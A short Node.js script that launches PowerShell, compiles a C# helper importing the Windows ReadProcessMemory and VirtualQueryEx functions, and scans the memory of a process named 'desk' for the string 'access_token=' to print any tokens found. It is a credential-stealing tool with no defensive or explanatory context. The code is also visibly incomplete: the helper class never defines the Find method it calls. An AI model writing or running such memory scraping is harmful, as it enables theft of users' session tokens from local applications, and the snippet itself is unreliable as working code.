import { spawnSync } from "node:child_process"
const script = `
$src = @"
using System; using System.Runtime.InteropServices;
public class K {
  [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, int n, out IntPtr r);
  [DllImport("kernel32.dll")] public static extern int VirtualQueryEx(IntPtr h, IntPtr a, IntPtr m, int n);
}
"@
Add-Type -TypeDefinition $src
[K]::Find((Get-Process desk).Id, 'access_token=')
`
const r = spawnSync("powershell", ["-NoProfile", "-Command", script], { encoding: "utf8" })
console.log(r.stdout)
